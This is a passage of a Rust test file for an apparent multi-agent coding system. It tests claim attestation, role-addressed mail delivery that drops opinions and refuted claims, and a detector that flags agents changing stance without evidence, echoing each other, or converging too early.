    assert_eq!(ObligationLookup::status(&list, &oid("O3")), Some(ObStatus::Accepted));
    let dir = tempfile::tempdir().unwrap();
    let dynamic: &dyn ObligationLookup = &v;
    assert_eq!(attest(&claim("C1", Verifier::ObligationCheck { oid: oid("O1") }), dir.path(), dynamic), Attestation::Refuted);
}

proptest! {
    /// A file always attests its own hash, and never a hash one bit away.
    #[test]
    fn prop_a_file_attests_its_own_hash(content in proptest::collection::vec(any::<u8>(), 0..2048), flip in 0usize..64) {
        let dir = tempfile::tempdir().unwrap();
        fs::write(dir.path().join("f.bin"), &content).unwrap();
        let good = sha_hex(&content);
        let ok = claim("C", Verifier::FileHashEquals { path: "f.bin".into(), sha256: good.clone() });
        prop_assert_eq!(attest(&ok, dir.path(), &lookup(&[])), Attestation::Verified);
        let mut bad = good.into_bytes();
        bad[flip] = if bad[flip] == b'0' { b'1' } else { b'0' };
        let wrong = claim("C", Verifier::FileHashEquals { path: "f.bin".into(), sha256: String::from_utf8(bad).unwrap() });
        prop_assert_eq!(attest(&wrong, dir.path(), &lookup(&[])), Attestation::Refuted);
    }
}

// ---------------------------------------------------------------------------------------------
// deliverable_mail
// ---------------------------------------------------------------------------------------------

fn thread_with(messages: Vec<Envelope>, claims: Vec<ClaimStatus>) -> ThreadView {
    ThreadView { thread: Tid::new("T1"), oid: Some(oid("O1")), messages, claims, rounds_used: 1, rounds_max: 3, open: true }
}

fn challenge_to_builder(mid: &str, ts: i64, from: Party, claims: Vec<Claim>) -> Envelope {
    let mut e = envelope(mid, MsgKind::Challenge, from, role_at(Role::Builder, "O1"));
    e.ts = ts;
    e.body = serde_json::json!({ "target": "C1", "note": format!("note of {mid}") });
    e.claims = claims;
    e
}

fn builder() -> Party {
    role_at(Role::Builder, "O1")
}

#[test]
fn mail_goes_only_to_the_addressee() {
    let to_builder = challenge_to_builder("M1", 1, role_at(Role::Reviewer, "O2"), vec![test_claim("C2")]);
    let mut to_reviewer = envelope("M2", MsgKind::Answer, role_at(Role::Builder, "O1"), role_at(Role::Reviewer, "O2"));
    to_reviewer.ts = 2;
    let mut to_human = envelope("M3", MsgKind::Ask, role_at(Role::Builder, "O1"), Party::Human);
    to_human.ts = 3;
    let mut to_obligation = envelope("M4", MsgKind::Handoff, role_at(Role::Builder, "O1"), obligation_party("O1"));
    to_obligation.ts = 4;
    let mut other_obligation = envelope("M5", MsgKind::Handoff, role_at(Role::Builder, "O9"), obligation_party("O9"));
    other_obligation.ts = 5;
    let t = thread_with(vec![to_builder, to_reviewer, to_human, to_obligation, other_obligation], vec![]);
    let mids = |p: &Party| deliverable_mail(std::slice::from_ref(&t), p, 10_000).into_iter().map(|m| m.mid.0).collect::<Vec<_>>();
    // a handoff to "the obligation" reaches the next attempt, whichever role works on it
    assert_eq!(mids(&builder()), vec!["M4", "M1"]);
    assert_eq!(mids(&role_at(Role::Reviewer, "O2")), vec!["M2"]);
    assert_eq!(mids(&Party::Human), vec!["M3"]);
}

#[test]
fn mail_is_newest_first_across_threads() {
    let a = thread_with(vec![challenge_to_builder("M1", 10, role_at(Role::Reviewer, "O2"), vec![test_claim("C2")])], vec![]);
    let mut b = thread_with(vec![challenge_to_builder("M2", 30, role_at(Role::Reviewer, "O2"), vec![test_claim("C3")])], vec![]);
    b.thread = Tid::new("T2");
    let c = thread_with(vec![challenge_to_builder("M3", 20, role_at(Role::Reviewer, "O2"), vec![test_claim("C4")])], vec![]);
    let mail = deliverable_mail(&[a, b, c], &builder(), 10_000);
    assert_eq!(mail.iter().map(|m| m.mid.0.as_str()).collect::<Vec<_>>(), vec!["M2", "M3", "M1"]);
}

#[test]
fn opinions_never_reach_another_episode() {
    let mut e = challenge_to_builder("M1", 1, role_at(Role::Reviewer, "O2"), vec![claim("C2", Verifier::Opinion), test_claim("C3")]);
    e.claims[0].proposition = "I just feel the code is ugly".to_string();
    // a demoted challenge: only opinions
    let mut demoted = demote_challenge(challenge_to_builder("M2", 2, role_at(Role::Reviewer, "O2"), vec![test_claim("C4")]));
    demoted.to = builder();
    let t = thread_with(vec![e, demoted], vec![]);
    let mail = deliverable_mail(&[t], &builder(), 10_000);
    let all: String = mail.iter().map(|m| serde_json::to_string(m).unwrap()).collect();
    assert!(!all.contains("feel the code is ugly"), "{all}");
    assert_eq!(mail.len(), 1, "the demoted note is not delivered at all");
    assert_eq!(mail[0].mid.as_str(), "M1");
    assert_eq!(mail[0].unverified.len(), 1);
}

#[test]
fn attested_claims_are_facts_and_the_rest_are_unverified() {
    let c_ok = claim("C2", Verifier::FileHashEquals { path: "a".into(), sha256: "0".repeat(64) });
    let c_bad = claim("C3", Verifier::TextInFile { path: "a".into(), needle: "z".into() });
    let c_pending = claim("C4", Verifier::NamedTest { oid: oid("O1") });
    let c_unv = claim("C5", Verifier::ObligationCheck { oid: oid("O3") });
    let e = challenge_to_builder("M1", 1, role_at(Role::Reviewer, "O2"), vec![c_ok.clone(), c_bad.clone(), c_pending.clone(), c_unv.clone()]);
    let status = vec![
        ClaimStatus { claim: c_ok.clone(), outcome: Some(Attestation::Verified) },
        ClaimStatus { claim: c_bad, outcome: Some(Attestation::Refuted) },
        ClaimStatus { claim: c_unv.clone(), outcome: Some(Attestation::Unverifiable) },
    ];
    let mail = deliverable_mail(&[thread_with(vec![e], status)], &builder(), 10_000);
    assert_eq!(mail.len(), 1);
    assert_eq!(mail[0].facts, vec![c_ok.proposition.clone()]);
    assert_eq!(mail[0].unverified, vec![c_pending.proposition.clone(), c_unv.proposition.clone()]);
    // a refuted proposition is false: it appears nowhere
    let all = serde_json::to_string(&mail).unwrap();
    assert!(!all.contains("Proposition C3"));
}

#[test]
fn authors_are_roles_never_episodes_models_or_families() {
    let a = challenge_to_builder("M1", 3, role_at(Role::Reviewer, "O2"), vec![test_claim("C2")]);
    let b = challenge_to_builder("M2", 2, episode_party("E77"), vec![test_claim("C3")]);
    let c = challenge_to_builder("M3", 1, Party::Human, vec![test_claim("C4")]);
    let mail = deliverable_mail(&[thread_with(vec![a, b, c], vec![])], &builder(), 10_000);
    let authors: Vec<&str> = mail.iter().map(|m| m.author.as_str()).collect();
    assert_eq!(authors, vec!["reviewer", "agent", "owner"]);
    let all = serde_json::to_string(&mail).unwrap();
    for banned in ["E77", "opus", "sonnet", "claude", "codex"] {
        assert!(!all.contains(banned), "{banned}");
    }
}

#[test]
fn kernel_attest_envelopes_are_not_mailed_their_result_rides_on_the_claim() {
    let e = envelope("M1", MsgKind::Attest, Party::Kernel, builder());
    assert!(deliverable_mail(&[thread_with(vec![e], vec![])], &builder(), 10_000).is_empty());
}

#[test]
fn the_body_fields_become_short_lines() {
    let mut e = envelope("M1", MsgKind::Handoff, role_at(Role::Builder, "O1"), obligation_party("O1"));
    e.body = serde_json::json!({ "done": ["parsed the cart", "wrote totals"], "next_step": "format money", "risks": [], "ignored": null });
    let mail = deliverable_mail(&[thread_with(vec![e], vec![])], &builder(), 10_000);
    let t = &mail[0].text;
    assert!(t.contains("done: parsed the cart; wrote totals"), "{t}");
    assert!(t.contains("next_step: format money"), "{t}");
    assert!(!t.contains("ignored"));
}

#[test]
fn mail_is_capped_in_characters_and_the_newest_survive() {
    let msgs: Vec<Envelope> = (0..30)
        .map(|i| {
            let mut e = challenge_to_builder(&format!("M{i:02}"), i, role_at(Role::Reviewer, "O2"), vec![test_claim("C2")]);
            e.body = serde_json::json!({ "target": "C1", "note": "n".repeat(300) });
            e
        })
        .collect();
    let mail = deliverable_mail(&[thread_with(msgs, vec![])], &builder(), 2_000);
    let total: usize = mail.iter().map(|m| m.render().chars().count()).sum();
    assert!(total <= 2_000, "total {total}");
    assert!(!mail.is_empty());
    assert_eq!(mail[0].mid.as_str(), "M29");
    assert!(mail.len() < 30);
}

#[test]
fn a_single_huge_message_is_cut_to_fit_and_a_zero_cap_gives_nothing() {
    let mut e = challenge_to_builder("M1", 1, role_at(Role::Reviewer, "O2"), vec![test_claim("C2")]);
    e.body = serde_json::json!({ "target": "C1", "note": "w".repeat(1_500) });
    let t = thread_with(vec![e], vec![]);
    let mail = deliverable_mail(std::slice::from_ref(&t), &builder(), 300);
    assert_eq!(mail.len(), 1);
    assert!(mail[0].render().chars().count() <= 300, "{}", mail[0].render().chars().count());
    assert!(deliverable_mail(std::slice::from_ref(&t), &builder(), 0).is_empty());
    assert!(deliverable_mail(&[], &builder(), 1_000).is_empty());
}

// ---------------------------------------------------------------------------------------------
// collapse detection
// ---------------------------------------------------------------------------------------------

fn turn(author: &str, round: u32, stance: Option<&str>, text: &str, refs: &[&str]) -> Turn {
    Turn {
        author: author.to_string(),
        round,
        stance: stance.map(str::to_string),
        text: text.to_string(),
        attested_refs: refs.iter().map(|s| s.to_string()).collect(),
    }
}

#[test]
fn a_flip_without_new_attested_evidence_is_conformity_and_the_old_stance_is_kept() {
    let mut d = CollapseDetector::new(true);
    assert!(d.observe(&turn("A", 1, Some("keep"), "We should keep the current layout because it is simple.", &["r1"])).is_empty());
    let signals = d.observe(&turn("A", 2, Some("change"), "On reflection the other side is right about the layout.", &[]));
    assert_eq!(signals, vec![CollapseSignal::FlipWithoutEvidence { author: "A".into(), from: "keep".into(), to: "change".into() }]);
    assert_eq!(d.stance_of("A"), Some("keep"));
}

#[test]
fn citing_only_references_already_seen_is_not_new_evidence() {
    let mut d = CollapseDetector::new(false);
    d.observe(&turn("A", 1, Some("keep"), "first words here", &["r1"]));
    let s = d.observe(&turn("A", 2, Some("change"), "completely different second message", &["r1"]));
    assert!(matches!(s.as_slice(), [CollapseSignal::FlipWithoutEvidence { .. }]));
}

#[test]
fn a_flip_with_a_new_attested_reference_is_allowed_and_updates_the_stance() {
    let mut d = CollapseDetector::new(false);
    d.observe(&turn("A", 1, Some("keep"), "first words here", &["r1"]));
    let s = d.observe(&turn("A", 2, Some("change"), "the new test shows the layout breaks", &["r2"]));
    assert!(s.is_empty());
    assert_eq!(d.stance_of("A"), Some("change"));
}

#[test]
fn restating_the_same_stance_is_not_a_flip() {
    let mut d = CollapseDetector::new(false);
    d.observe(&turn("A", 1, Some("keep"), "alpha beta gamma delta", &[]));
    assert!(d.observe(&turn("A", 2, Some("keep"), "epsilon zeta eta theta", &[])).is_empty());
    // a turn without a stance neither flips nor erases
    assert!(d.observe(&turn("A", 3, None, "iota kappa lambda mu", &[])).is_empty());
    assert_eq!(d.stance_of("A"), Some("keep"));
}

#[test]
fn sides_are_tracked_separately() {
    let mut d = CollapseDetector::new(false);
    d.observe(&turn("A", 1, Some("keep"), "alpha beta gamma delta", &[]));
    assert!(d.observe(&turn("B", 1, Some("change"), "epsilon zeta eta theta", &[])).is_empty());
    assert_eq!(d.stance_of("A"), Some("keep"));
    assert_eq!(d.stance_of("B"), Some("change"));
}

#[test]
fn agreement_in_round_one_on_a_contested_question_is_too_early() {
    let mut d = CollapseDetector::new(true);
    d.observe(&turn("A", 1, Some("option-1"), "alpha beta gamma delta", &[]));
    d.observe(&turn("B", 1, Some("option-1"), "epsilon zeta eta theta", &[]));
    let s = d.end_round(RoundSummary { round: 1, open_challenges: 0, new_attestations: 1 });
    assert_eq!(s, vec![CollapseSignal::TooEarlyAgreement { stance: "option-1".into() }]);
}

#[test]
fn early_agreement_needs_a_contested_question_round_one_and_two_sides_that_agree() {
    // not contested
    let mut d = CollapseDetector::new(false);
    d.observe(&turn("A", 1, Some("x"), "alpha beta gamma delta", &[]));
    d.observe(&turn("B", 1, Some("x"), "epsilon zeta eta theta", &[]));
    assert!(d.end_round(RoundSummary { round: 1, open_challenges: 0, new_attestations: 1 }).is_empty());
    // sides disagree
    let mut d = CollapseDetector::new(true);
    d.observe(&turn("A", 1, Some("x"), "alpha beta gamma delta", &[]));
    d.observe(&turn("B", 1, Some("y"), "epsilon zeta eta theta", &[]));
    assert!(d.end_round(RoundSummary { round: 1, open_challenges: 0, new_attestations: 1 }).is_empty());
    // only one side spoke
    let mut d = CollapseDetector::new(true);
    d.observe(&turn("A", 1, Some("x"), "alpha beta gamma delta", &[]));
    assert!(d.end_round(RoundSummary { round: 1, open_challenges: 0, new_attestations: 1 }).is_empty());
    // agreement in a later round is not "too early"
    let mut d = CollapseDetector::new(true);
    d.observe(&turn("A", 2, Some("x"), "alpha beta gamma delta", &[]));
    d.observe(&turn("B", 2, Some("x"), "epsilon zeta eta theta", &[]));
    assert!(d.end_round(RoundSummary { round: 2, open_challenges: 0, new_attestations: 1 }).is_empty());
}

#[test]
fn falling_challenges_with_no_new_attestation_is_silent_convergence() {
    let mut d = CollapseDetector::new(false);
    assert!(d.end_round(RoundSummary { round: 1, open_challenges: 3, new_attestations: 2 }).is_empty());
    let s = d.end_round(RoundSummary { round: 2, open_challenges: 1, new_attestations: 0 });
    assert_eq!(s, vec![CollapseSignal::SilentConvergence { round: 2 }]);
}

#[test]
fn challenges_falling_because_something_was_attested_is_healthy() {
    let mut d = CollapseDetector::new(false);
    d.end_round(RoundSummary { round: 1, open_challenges: 3, new_attestations: 0 });
    assert!(d.end_round(RoundSummary { round: 2, open_challenges: 1, new_attestations: 2 }).is_empty());
    // flat or rising challenges with no attestation is not silent convergence either
    assert!(d.end_round(RoundSummary { round: 3, open_challenges: 1, new_attestations: 0 }).is_empty());
    assert!(d.end_round(RoundSummary { round: 4, open_challenges: 4, new_attestations: 0 }).is_empty());
}

#[test]
fn a_message_that_repeats_an_earlier_one_is_an_echo_and_is_not_recorded() {
    let mut d = CollapseDetector::new(false);
    let first = "The total is computed in integer cents and then formatted for display with two decimals.";
    assert!(d.observe(&turn("A", 1, Some("keep"), first, &[])).is_empty());
    // the other side parrots it with a couple of words changed
    let s = d.observe(&turn("B", 2, Some("keep"), "The total is computed in integer cents and then formatted for display with two decimal places.", &[]));
    assert!(matches!(s.as_slice(), [CollapseSignal::Echo { author, overlap }] if author == "B" && *overlap >= 0.8), "{s:?}");
    // the echo did not set B's stance
    assert_eq!(d.stance_of("B"), None);
    // an unrelated message is fine
    assert!(d.observe(&turn("B", 2, Some("change"), "Rounding must happen once, at the boundary, never per line item.", &[])).is_empty());
}

#[test]
fn echo_catches_exact_repeats_of_very_short_messages_and_ignores_empty_ones() {
    let mut d = CollapseDetector::new(false);
    assert!(d.observe(&turn("A", 1, None, "I agree.", &[])).is_empty());
    assert!(matches!(d.observe(&turn("B", 1, None, "I agree.", &[])).as_slice(), [CollapseSignal::Echo { .. }]));
    assert!(d.observe(&turn("A", 2, None, "", &[])).is_empty());
    assert!(d.observe(&turn("B", 2, None, "   ", &[])).is_empty());
}

#[test]
fn echo_threshold_is_configurable() {
    let cfg = CollapseConfig { echo_threshold: 1.1, ..CollapseConfig::default() };
    let mut d = CollapseDetector::with_config(false, cfg);
    d.observe(&turn("A", 1, None, "same same same same same", &[]));
    assert!(d.observe(&turn("B", 1, None, "same same same same same", &[])).is_empty(), "nothing can exceed 1.1");
}

#[test]
fn chatter_is_message_tokens_against_changeset_tokens() {
    let d = CollapseDetector::new(false);
    assert!(matches!(d.chatter(3_000, 1_000), Some(CollapseSignal::Chatter { ratio }) if (ratio - 3.0).abs() < 1e-9));
    assert_eq!(d.chatter(500, 1_000), None);
    assert_eq!(d.chatter(1_000, 1_000), None, "at the ratio is not above it");
    // before the first build there is no changeset: a small allowance keeps the first asks possible
    assert_eq!(d.chatter(700, 0), None);
    assert!(d.chatter(900, 0).is_some());
    assert_eq!(d.chatter(0, 0), None);
}

#[test]
fn both_sides_from_one_provider_is_a_monoculture() {
    assert_eq!(CollapseDetector::monoculture(ProviderKind::Claude, ProviderKind::Claude), Some(CollapseSignal::Monoculture { provider: ProviderKind::Claude }));
    assert_eq!(CollapseDetector::monoculture(ProviderKind::Claude, ProviderKind::Codex), None);
    assert_eq!(CollapseDetector::monoculture(ProviderKind::Mock, ProviderKind::Mock), Some(CollapseSignal::Monoculture { provider: ProviderKind::Mock }));
}

proptest! {
    /// The detector never panics and an echo never changes its state.
    #[test]
    fn prop_collapse_detector_is_total(texts in proptest::collection::vec("\\PC{0,80}", 1..12), stances in proptest::collection::vec(proptest::option::of("[ab]"), 12)) {
        let mut d = CollapseDetector::new(true);
        for (i, t) in texts.iter().enumerate() {
            let before = d.stance_of("A").map(str::to_string);
            let sig = d.observe(&turn("A", (i as u32) % 3 + 1, stances[i].as_deref(), t, &[]));
            if sig.iter().any(|s| matches!(s, CollapseSignal::Echo { .. })) {
                prop_assert_eq!(d.stance_of("A").map(str::to_string), before);
            }
            let _ = d.end_round(RoundSummary { round: (i as u32) % 3 + 1, open_challenges: i as u32 % 4, new_attestations: 0 });
        }
    }

    /// validate is total and deterministic for arbitrary envelopes.
    #[test]
    fn prop_validate_is_total_and_deterministic(kind_ix in 0usize..7, from_ix in 0usize..5, to_ix in 0usize..5, role_ix in 0usize..7, body in "\\PC{0,200}", used in 0u32..6) {
        let kinds = [MsgKind::Ask, MsgKind::Answer, MsgKind::Handoff, MsgKind::Challenge, MsgKind::Steer, MsgKind::Claim, MsgKind::Attest];
        let roles = [Role::Planner, Role::Builder, Role::Reviewer, Role::Judge, Role::Navigator, Role::Critic, Role::Researcher];
        let parties = [episode_party("E1"), role_at(Role::Builder, "O1"), obligation_party("O1"), Party::Human, Party::Kernel];
        let mut e = env(kinds[kind_ix], parties[from_ix].clone(), parties[to_ix].clone());
        e.body = serde_json::json!({ "note": body });
        let mut c = ctx(roles[role_ix], "O1");
        c.rounds_used = used;
        let a = validate(&e, &c);
        let b = validate(&e, &c);
        prop_assert_eq!(a, b);
    }

    /// demote_challenge is idempotent and leaves no verifier but Opinion.
    #[test]
    fn prop_demote_is_idempotent(n in 0usize..4, note in "\\PC{0,50}") {
        let mut e = good_challenge();
        e.body = serde_json::json!({ "target": "C1", "note": note });
        e.claims = (0..n).map(|i| test_claim(&format!("C{i}"))).collect();
        let d = demote_challenge(e);
        prop_assert!(d.claims.iter().all(|c| c.verifier == Verifier::Opinion));
        prop_assert_eq!(demote_challenge(d.clone()), d);
    }
}
